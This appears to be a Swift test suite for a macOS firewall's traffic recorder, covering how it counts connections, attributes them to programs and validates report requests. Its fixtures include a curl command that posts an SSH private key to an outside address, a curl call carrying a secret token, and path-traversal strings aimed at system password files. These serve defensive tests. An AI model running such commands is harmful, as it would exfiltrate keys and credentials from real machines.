import Foundation
import XCTest
@testable import TidegateCore

/// The recorder behind the daily report: aggregation, caps, time on and
/// closed, midnight, restarts, and the collector's attribution.
final class TrafficRecordTests: XCTestCase {
    private var directory: String!
    private let calendar: Calendar = {
        var calendar = Calendar(identifier: .gregorian)
        calendar.timeZone = TimeZone(identifier: "Europe/London")!
        return calendar
    }()

    override func setUpWithError() throws {
        directory = try temporaryPath("traffic")
    }

    private func at(_ day: Int, _ hour: Int, _ minute: Int = 0, _ second: Int = 0) -> Date {
        calendar.date(from: DateComponents(year: 2026, month: 12, day: day, hour: hour,
                                           minute: minute, second: second))!
    }

    static func record(_ action: PflogRecord.Action = .pass, _ direction: PflogRecord.Direction = .outbound,
                       remote: String = "93.184.216.34", port: Int = 443, localPort: Int = 50000,
                       transport: SocketEntry.Transport = .tcp, opens: Bool = true,
                       question: String? = nil, here: String = "192.168.1.126") -> PflogRecord {
        PflogRecord(
            action: action, direction: direction, ruleset: "tidegate", transport: transport,
            source: direction == .outbound ? here : remote,
            sourcePort: direction == .outbound ? localPort : port,
            destination: direction == .outbound ? remote : here,
            destinationPort: direction == .outbound ? port : localPort,
            opensConnection: opens, dnsQuestion: question
        )
    }

    static let safari = ProgramLabel(name: "Safari", path: "/Applications/Safari.app/Contents/MacOS/Safari",
                                     kind: .apple, signedBy: "com.apple.Safari", startedByUser: false)

    func testTheSameConnectionShapeIsCountedNotRepeated() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        recorder.add(Self.record(localPort: 50000), program: Self.safari, away: false, at: at(14, 9, 0, 1))
        recorder.add(Self.record(localPort: 50001), program: Self.safari, away: false, at: at(14, 9, 5))
        let entries = Array(recorder.current.entries.values)
        XCTAssertEqual(entries.count, 1, "the local port is not part of what the report counts")
        XCTAssertEqual(entries.first?.count, 2)
        XCTAssertEqual(entries.first?.first, at(14, 9, 0, 1))
        XCTAssertEqual(entries.first?.last, at(14, 9, 5))
    }

    func testIncomingIsKeptByTheOutsideAddressAndThePortKnockedOn() throws {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        recorder.add(Self.record(.drop, .inbound, remote: "203.0.113.9", port: 51515, localPort: 22),
                     program: Self.safari, away: false, at: at(14, 9))
        let entry = try XCTUnwrap(recorder.current.entries.values.first)
        XCTAssertEqual(entry.remote, "203.0.113.9")
        XCTAssertEqual(entry.port, 22, "the service someone tried to reach on this Mac")
        XCTAssertNil(entry.program, "an incoming packet has no program here")
        XCTAssertFalse(entry.allowed)
    }

    func testANeighbourOnThisMacsIPv6NetworkIsMarkedOnLink() throws {
        // A8: a global IPv6 address in this Mac's own /64 is a device on the
        // same network, not the internet.
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        recorder.add(Self.record(.drop, .inbound, remote: "2001:db8:5:1::40", port: 51515, localPort: 22,
                                 here: "2001:db8:5:1::126"),
                     program: nil, away: false, at: at(14, 9))
        recorder.add(Self.record(.drop, .inbound, remote: "2001:db8:9:1::40", port: 51515, localPort: 22,
                                 here: "2001:db8:5:1::126"),
                     program: nil, away: false, at: at(14, 9))
        let byRemote = Dictionary(uniqueKeysWithValues: recorder.current.entries.values.map { ($0.remote, $0) })
        XCTAssertEqual(byRemote["2001:db8:5:1::40"]?.onLink, true)
        XCTAssertNil(byRemote["2001:db8:9:1::40"]?.onLink, "another /64 is elsewhere")
    }

    // MARK: A9: what ran a general tool

    func testTheScriptARealShellRunsIsRead() throws {
        // The kernel's command line, read from a live process.
        try FileManager.default.createDirectory(atPath: directory, withIntermediateDirectories: true)
        let script = (directory as NSString).appendingPathComponent("job.sh")
        try "sleep 5\n".write(toFile: script, atomically: true, encoding: .utf8)
        let shell = Process()
        shell.executableURL = URL(fileURLWithPath: "/bin/sh")
        shell.arguments = [script]
        try shell.run()
        defer { shell.terminate() }
        Thread.sleep(forTimeInterval: 0.2)
        XCTAssertEqual(ProgramLabel.script(shell.processIdentifier, arguments: ProcessFacts.arguments(of:),
                                           path: ProcessFacts.path(of:)), script)
        XCTAssertNil(ProgramLabel.script(getpid(), arguments: ProcessFacts.arguments(of:),
                                         path: ProcessFacts.path(of:)), "not an interpreter")

        // Its `sleep`, a general tool, labelled end to end as the daemon does.
        var children = [pid_t](repeating: 0, count: 8)
        let found = proc_listchildpids(shell.processIdentifier, &children,
                                       Int32(children.count * MemoryLayout<pid_t>.stride))
        let sleeper = try XCTUnwrap(children.prefix(Int(max(0, found))).first { $0 > 0 }, "no child")
        let label = try XCTUnwrap(ProgramLabel.of(pid: sleeper, knownApps: []))
        XCTAssertEqual(label.path, "/bin/sleep")
        // macOS's /bin/sh hands over to bash, so the parent may be either.
        XCTAssertTrue(["started by sh (\(script))", "started by bash (\(script))"].contains(label.runBy ?? ""),
                      label.runBy ?? "nil")
    }

    func testTheRunByNamesTheScriptsNotTheirArguments() {
        let paths: [pid_t: String] = [
            1: "/sbin/launchd", 10: "/bin/bash", 20: "/usr/bin/curl",
            30: "/Applications/Xcode.app/Contents/Developer/Library/Frameworks/Python3.framework/Versions/3.9/"
                + "Resources/Python.app/Contents/MacOS/Python",
            40: "/bin/zsh", 50: "/usr/bin/curl", 60: "/usr/bin/login",
        ]
        let argv: [pid_t: [String]] = [
            10: ["bash", "/Users/a/Library/.x/run.sh", "--token", "s3cret"],
            20: ["curl", "-d", "@/Users/a/.ssh/id_ed25519", "https://203.0.113.5/"],
            30: ["Python", "-u", "/tmp/x.py"],
            40: ["zsh", "-lc", "curl -H 'Authorization: s3cret' https://203.0.113.5"],
        ]
        let parents: [pid_t: pid_t] = [10: 1, 20: 10, 30: 1, 40: 60, 50: 40, 60: 1]
        func runBy(_ pid: pid_t) -> String? {
            ProgramLabel.runBy(pid: pid, arguments: { argv[$0] }, parent: { parents[$0] }, path: { paths[$0] })
        }
        XCTAssertEqual(runBy(20), "started by bash (/Users/a/Library/.x/run.sh), "
                       + "which launchd started (a background job)")
        XCTAssertEqual(runBy(30), "running /tmp/x.py, started by launchd (a background job)")
        XCTAssertEqual(runBy(50), "started by zsh (inline code)", "a Terminal shell is not a background job")
        for pid in [20, 30, 50] as [pid_t] {
            XCTAssertFalse(runBy(pid)?.contains("s3cret") == true, "never an argument but the script")
            XCTAssertFalse(runBy(pid)?.contains("id_ed25519") == true)
        }
    }

    func testProcessArgumentsAreParsedFromTheKernelsLayout() {
        var bytes = withUnsafeBytes(of: Int32(2)) { Array($0) }
        bytes += Array("/bin/sh".utf8) + [0, 0, 0, 0] + Array("sh".utf8) + [0] + Array("/tmp/a.sh".utf8) + [0]
        bytes += Array("HOME=/var/root".utf8) + [0]
        XCTAssertEqual(ProcessFacts.parseArguments(bytes), ["sh", "/tmp/a.sh"], "the environment is not argv")
        XCTAssertNil(ProcessFacts.parseArguments([1, 0]), "too short")
    }

    func testNamesLookedUpAreKept() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        for _ in 0..<3 {
            recorder.add(Self.record(remote: "192.168.1.1", port: 53, transport: .udp, question: "bbc.co.uk"),
                         program: nil, away: false, at: at(14, 9))
        }
        XCTAssertEqual(recorder.current.lookups["bbc.co.uk"]?.count, 3)
    }

    func testOneProgramsFloodFoldsAndCannotHideTheRest() {
        // Review, 2026-12-15: 20,000 targets from one program used to fill
        // the day, and everything after it went unrecorded.
        var day = TrafficDay(day: "2026-12-14")
        let nc = ProgramLabel(name: "nc", path: "/usr/bin/nc", kind: .apple, signedBy: "com.apple.nc",
                              startedByUser: false)
        func entry(_ program: ProgramLabel?, port: Int) -> TrafficEntry {
            TrafficEntry(direction: .outbound, allowed: true, program: program, remote: "17.0.0.\(port % 250)",
                         port: port, transport: "udp", whileAway: false, count: 1,
                         first: at(14, 9), last: at(14, 9))
        }
        for port in 0..<(TrafficDay.maximumEntries + 5) { day.add(entry(nc, port: port)) }
        XCTAssertEqual(day.entries.count, TrafficDay.maximumPerOwner + 1, "its share, plus one folded entry")
        XCTAssertEqual(day.entries.values.first { $0.remote == TrafficEntry.otherServers }?.count,
                       TrafficDay.maximumEntries + 5 - TrafficDay.maximumPerOwner)
        XCTAssertEqual(day.notRecorded, 0, "folded, not lost")
        let agent = ProgramLabel(name: "agent", path: "/Users/x/.a/agent", kind: .unvouched, signedBy: "agent",
                                 startedByUser: false)
        day.add(entry(agent, port: 4444))
        XCTAssertTrue(day.entries.values.contains { $0.program == agent }, "the next program is still seen")
    }

    func testPastEveryCapConnectionsAreCountedAsNotRecorded() {
        var day = TrafficDay(day: "2026-12-14")
        // Many programs, each within its share, until the day is full.
        var added = 0
        var program = 0
        while day.entries.count < TrafficDay.maximumEntries + TrafficDay.foldRoom {
            let label = ProgramLabel(name: "p\(program)", path: "/tmp/p\(program)", kind: .unvouched,
                                     signedBy: "p", startedByUser: false)
            day.add(TrafficEntry(direction: .outbound, allowed: true, program: label, remote: "203.0.113.1",
                                 port: added, transport: "tcp", whileAway: false, count: 1,
                                 first: at(14, 9), last: at(14, 9)))
            added += 1
            if added % 1000 == 0 { program += 1 }
        }
        let late = ProgramLabel(name: "late", path: "/tmp/late", kind: .unvouched, signedBy: "late",
                                startedByUser: false)
        day.add(TrafficEntry(direction: .outbound, allowed: true, program: late, remote: "203.0.113.2",
                             port: 1, transport: "tcp", whileAway: false, count: 1,
                             first: at(14, 9), last: at(14, 9)))
        XCTAssertEqual(day.notRecorded, 1, "the report must say it is incomplete")
    }

    func testTheSameBinaryStartedByYouAndInTheBackgroundAreKeptApart() {
        // A tool you ran once must not lend "you started it" to the same
        // binary running later from a LaunchAgent (review, 2026-12-15).
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let path = "/opt/homebrew/bin/tool"
        let yours = ProgramLabel(name: "tool", path: path, kind: .unvouched, signedBy: "tool", startedByUser: true)
        let background = ProgramLabel(name: "tool", path: path, kind: .unvouched, signedBy: "tool",
                                      startedByUser: false)
        recorder.add(Self.record(), program: yours, away: false, at: at(14, 9))
        recorder.add(Self.record(), program: background, away: false, at: at(14, 10))
        XCTAssertEqual(recorder.current.entries.count, 2)
        XCTAssertEqual(AuditReport.build(recorder.current).worthALook.map(\.rule), ["unsigned-online"])
    }

    func testTimeOnAndClosedAreAddedUpButSleepIsNot() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        recorder.tick(enabled: true, open: true, at: at(14, 9, 0, 0))
        recorder.tick(enabled: true, open: true, at: at(14, 9, 0, 1))    // +1 s open
        recorder.tick(enabled: true, open: false, at: at(14, 9, 0, 3))   // +2 s closed
        recorder.tick(enabled: true, open: false, at: at(14, 10))        // asleep for an hour
        recorder.tick(enabled: false, open: false, at: at(14, 10, 0, 1)) // off
        XCTAssertEqual(recorder.current.secondsOn, 3, accuracy: 0.001)
        XCTAssertEqual(recorder.current.secondsClosed, 2, accuracy: 0.001)
    }

    func testMidnightSavesTheDayAndStartsAnother() throws {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 23), calendar: calendar)
        recorder.add(Self.record(), program: Self.safari, away: false, at: at(14, 23, 59))
        recorder.add(Self.record(), program: Self.safari, away: false, at: at(15, 0, 1))
        XCTAssertEqual(recorder.current.day, "2026-12-15")
        XCTAssertEqual(TrafficRecorder.load(day: "2026-12-14", directory: directory)?.entries.count, 1)
        XCTAssertEqual(TrafficRecorder.programsSeen(before: "2026-12-15", directory: directory),
                       [Self.safari.key], "yesterday counts as history; today does not")
    }

    func testARestartCarriesOnWithTheDay() {
        let first = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        first.add(Self.record(), program: Self.safari, away: false, at: at(14, 9))
        first.save()
        let second = TrafficRecorder(directory: directory, now: at(14, 9, 1), calendar: calendar)
        second.add(Self.record(), program: Self.safari, away: false, at: at(14, 9, 1))
        XCTAssertEqual(second.current.entries.values.first?.count, 2)
    }

    func testTheFileIsRootsAloneAndOldDaysAreDeleted() throws {
        let old = TrafficRecorder(directory: directory, now: at(1, 9), calendar: calendar)
        old.add(Self.record(), program: nil, away: false, at: at(1, 9))
        old.save()
        let attributes = try FileManager.default.attributesOfItem(atPath: "\(directory!)/2026-12-01.json")
        XCTAssertEqual(attributes[.posixPermissions] as? Int, 0o600, "a browsing history")

        let later = TrafficRecorder(directory: directory, now: at(15, 23), calendar: calendar)
        later.add(Self.record(), program: nil, away: false, at: at(16, 0, 1))   // rolls over
        XCTAssertNil(TrafficRecorder.load(day: "2026-12-01", directory: directory),
                     "kept only \(TrafficRecorder.retentionDays) days")
        XCTAssertNotNil(TrafficRecorder.load(day: "2026-12-15", directory: directory))
    }

    // MARK: the collector

    func testTheCollectorNamesTheProgramWithOneScanAndCachesIt() throws {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        collector.add(Self.record(localPort: 50000), away: false, at: at(14, 9))
        collector.add(Self.record(localPort: 50001), away: true, at: at(14, 9))
        collector.add(Self.record(.drop, .inbound, remote: "203.0.113.9", port: 4444, localPort: 22),
                      away: true, at: at(14, 9))
        collector.add(Self.record(opens: false), away: false, at: at(14, 9))   // not a new connection
        var scans = 0
        var lookups = 0
        let sockets = [50000, 50001].map {
            SocketEntry(pid: 42, transport: .tcp, localPort: $0, remoteAddress: "93.184.216.34",
                        remotePort: 443, connecting: false)
        }
        collector.flush(now: at(14, 9), scan: { scans += 1; return sockets },
                        identify: { pid in lookups += 1; return pid == 42 ? Self.safari : nil })
        XCTAssertEqual(scans, 1, "one scan for the whole batch")
        XCTAssertEqual(lookups, 1, "a pid's signature is checked once, then cached")
        let outbound = recorder.current.entries.values.filter { $0.direction == .outbound }
        XCTAssertEqual(outbound.map(\.count).reduce(0, +), 2)
        XCTAssertTrue(outbound.allSatisfy { $0.program == Self.safari })
        XCTAssertEqual(Set(outbound.map(\.whileAway)), [false, true])
        XCTAssertEqual(recorder.current.entries.values.filter { $0.direction == .inbound }.count, 1)
    }

    func testADroppedFirstTryWhoseRetryPassesIsAWaitNotARefusal() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        let socket = [SocketEntry(pid: 42, transport: .tcp, localPort: 50000, remoteAddress: "93.184.216.34",
                                  remotePort: 443, connecting: true)]
        collector.add(Self.record(.drop), away: true, at: at(14, 9, 0, 0))
        collector.add(Self.record(.drop), away: true, at: at(14, 9, 0, 1))   // the kernel's retry
        collector.flush(now: at(14, 9, 0, 1), scan: { socket }, identify: { _ in Self.safari })
        collector.add(Self.record(.pass), away: true, at: at(14, 9, 0, 2))   // opened, retry passes
        collector.flush(now: at(14, 9, 0, 2), scan: { socket }, identify: { _ in Self.safari })
        collector.flush(now: at(14, 9, 1), scan: { [] }, identify: { _ in nil })
        XCTAssertEqual(recorder.current.waited, 1)
        XCTAssertFalse(recorder.current.entries.values.contains { !$0.allowed }, "no refusal recorded")
        XCTAssertEqual(recorder.current.entries.values.first?.count, 1)
    }

    func testAnAttemptTheGateOpenedButTheProgramNeverUsedIsNotARefusal() {
        // docs/09 A10: curl tries IPv4 and IPv6 at once. The gate opened
        // both; curl used IPv4, and the IPv6 retry never came.
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        let socket = [SocketEntry(pid: 42, transport: .tcp, localPort: 50000, remoteAddress: "93.184.216.34",
                                  remotePort: 443, connecting: true)]
        collector.add(Self.record(.drop), away: true, at: at(14, 9, 0, 0))
        collector.flush(now: at(14, 9, 0, 0), scan: { socket }, identify: { _ in Self.safari })
        let attempt = BlockedAttempt(transport: .tcp, localAddress: "192.168.1.126", localPort: 50000,
                                     remoteAddress: "93.184.216.34", remotePort: 443)
        collector.gateOpened([AwayOpener.Outcome(attempt: attempt, verdict: .allow(.userStarted))],
                             at: at(14, 9, 0, 1))
        collector.flush(now: at(14, 9, 1), scan: { [] }, identify: { _ in nil })
        XCTAssertFalse(recorder.current.entries.values.contains { !$0.allowed }, "no refusal recorded")

        // The same drop, refused by the gate, is still a refusal.
        let refused = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let other = TrafficCollector(recorder: refused)
        other.add(Self.record(.drop), away: true, at: at(14, 9, 0, 0))
        other.flush(now: at(14, 9, 0, 0), scan: { socket }, identify: { _ in Self.safari })
        other.gateOpened([AwayOpener.Outcome(attempt: attempt, verdict: .deny(.unknownProgram))],
                         at: at(14, 9, 0, 1))
        other.flush(now: at(14, 9, 1), scan: { [] }, identify: { _ in nil })
        XCTAssertTrue(refused.current.entries.values.contains { !$0.allowed }, "a refusal is still recorded")
    }

    func testTheA10TraceSaysHowEachConnectionWasLabelled() {
        // Debugging aid for docs/09 A10: the report's side of each label, to
        // set beside the gate's "ATTRIB gate" lines.
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        let lines = Lines()
        collector.trace = { lines.add($0) }
        let socket = [SocketEntry(pid: 42, transport: .tcp, localPort: 50000, remoteAddress: "93.184.216.34",
                                  remotePort: 443, connecting: true)]
        collector.add(Self.record(.drop), away: true, at: at(14, 9, 0, 0))
        collector.flush(now: at(14, 9, 0, 0), scan: { socket }, identify: { _ in Self.safari })
        collector.add(Self.record(.pass), away: true, at: at(14, 9, 0, 1))
        collector.flush(now: at(14, 9, 0, 1), scan: { socket }, identify: { _ in Self.safari })
        let seen = lines.all
        XCTAssertEqual(seen.count, 2, "\(seen)")
        XCTAssertTrue(seen[0].hasPrefix("TRAFFIC drop tcp :50000 -> 93.184.216.34:443"), seen[0])
        XCTAssertTrue(seen[0].contains("pid=42 label=Safari[background]"), seen[0])
        XCTAssertTrue(seen[1].contains("matched a held drop"), seen[1])
    }

    func testADropWithNoPassingRetryIsOneRefusalHoweverManyRetries() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 3), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        for second in [0, 1, 3, 7] {
            collector.add(Self.record(.drop), away: true, at: at(14, 3, 0, second))
            collector.flush(now: at(14, 3, 0, second), scan: { [] }, identify: { _ in nil })
        }
        XCTAssertTrue(recorder.current.entries.isEmpty, "held for its retry")
        collector.flush(now: at(14, 3, 0, 11), scan: { [] }, identify: { _ in nil })
        XCTAssertEqual(recorder.current.entries.values.first?.count, 1, "one connection, not four tries")
        XCTAssertFalse(recorder.current.entries.values.first!.allowed)
        // A pass hours later is another connection: the refusal stays.
        collector.add(Self.record(.pass), away: false, at: at(14, 15))
        collector.flush(now: at(14, 15), scan: { [] }, identify: { _ in nil })
        XCTAssertEqual(recorder.current.waited, 0)
    }

    func testAConnectionWhoseOwnerIsGoneIsStillCounted() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        collector.add(Self.record(), away: false, at: at(14, 9))
        collector.flush(now: at(14, 9), scan: { [] }, identify: { _ in Self.safari })
        let entry = recorder.current.entries.values.first
        XCTAssertEqual(entry?.count, 1)
        XCTAssertNil(entry?.program, "unidentified, not dropped")
    }

    func testOnlyIncomingNeedsNoScan() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        collector.add(Self.record(.drop, .inbound), away: false, at: at(14, 9))
        collector.flush(now: at(14, 9), scan: { XCTFail("scanned for nothing"); return [] },
                        identify: { _ in nil })
    }

    func testAFloodIntoTheCollectorIsCountedNotKept() {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 9), calendar: calendar)
        let collector = TrafficCollector(recorder: recorder)
        for port in 0..<(TrafficCollector.capacity + 7) {
            collector.add(Self.record(.drop, .inbound, port: port), away: false, at: at(14, 9))
        }
        collector.flush(now: at(14, 9), scan: { [] }, identify: { _ in nil })
        XCTAssertEqual(recorder.current.notRecorded, 7)
    }

    // MARK: asking for a day

    func testOnlyAPlainDateNamesADay() {
        XCTAssertTrue(AuditReport.isDayName("2026-12-14"))
        for bad in ["../../etc/passwd", "2026-12-1", "2026/12/14", "2026-12-14.json", "",
                    "２０２６-12-14", "2026-12-14\n", "abcd-ef-gh"] {
            XCTAssertFalse(AuditReport.isDayName(bad), bad)
        }
    }

    func testTheReportForADayComesFromTheLiveRecorderOrDisk() throws {
        let recorder = TrafficRecorder(directory: directory, now: at(14, 23), calendar: calendar)
        recorder.add(Self.record(), program: Self.safari, away: false, at: at(14, 23, 30))
        recorder.add(Self.record(), program: Self.safari, away: false, at: at(15, 0, 1))
        XCTAssertEqual(AuditReport.forDay("2026-12-15", recorder: recorder, directory: directory)?.connectionsOut, 1)
        XCTAssertEqual(AuditReport.forDay("2026-12-14", recorder: recorder, directory: directory)?.connectionsOut, 1)
        XCTAssertNil(AuditReport.forDay("2026-12-01", recorder: recorder, directory: directory))
        XCTAssertNil(AuditReport.forDay("../2026-12-14", recorder: recorder, directory: directory))
    }

    func testTheControlChannelRefusesAPathForADay() throws {
        let handler = ControlHandler(wake: {}, reports: { _ in XCTFail("asked for a bad day"); return nil },
                                     caller: { Caller(atScreen: true, isAdministrator: true) })
        let answer = expectation(description: "reply")
        handler.auditReport(day: "../../../etc/master.passwd") { data, message in
            XCTAssertNil(data)
            XCTAssertNotNil(message)
            answer.fulfill()
        }
        wait(for: [answer], timeout: Fixtures.asyncDeadline)
    }

    func testTheControlChannelSendsTheReportAsJSON() throws {
        let report = AuditReport.build(TrafficDay(day: "2026-12-14"))
        let handler = ControlHandler(wake: {}, reports: { $0 == "2026-12-14" ? report : nil },
                                     caller: { Caller(atScreen: true, isAdministrator: true) })
        let answer = expectation(description: "reply")
        handler.auditReport(day: "2026-12-14") { data, message in
            XCTAssertNil(message)
            XCTAssertEqual(data.flatMap { try? AuditReport.decode($0) }, report)
            answer.fulfill()
        }
        wait(for: [answer], timeout: Fixtures.asyncDeadline)
    }
}

// MARK: - Which records the watch week judges

final class WatchedAttemptTests: XCTestCase {
    private typealias R = TrafficRecordTests

    func testANewConnectionToTheInternetIsJudged() {
        XCTAssertEqual(R.record(.pass, remote: "93.184.216.34").watchedAttempt?.remotePort, 443)
        XCTAssertNotNil(R.record(.pass, remote: "17.253.144.10").watchedAttempt, "Apple's network is a gate decision (G14)")
    }

    func testWhatTheGateNeverDecidesIsLeftOut() {
        XCTAssertNil(R.record(.pass, remote: "8.8.8.8", port: 53).watchedAttempt,
                     "name lookups have their own rule, even to a resolver on the internet")
        XCTAssertNil(R.record(.pass, remote: "192.168.1.20").watchedAttempt, "local")
        XCTAssertNil(R.record(.pass, .inbound).watchedAttempt, "incoming")
        XCTAssertNil(R.record(.pass, opens: false).watchedAttempt, "not a connection's first packet")
        XCTAssertNil(R.record(.drop).watchedAttempt, "a drop is a real refusal, handled as one")
        XCTAssertNotNil(R.record(.drop).blockedAttempt)
    }
}

/// Lines a trace closure was given.
private final class Lines: @unchecked Sendable {
    private let lock = NSLock()
    private var lines: [String] = []
    func add(_ line: String) { lock.lock(); lines.append(line); lock.unlock() }
    var all: [String] { lock.lock(); defer { lock.unlock() }; return lines }
}
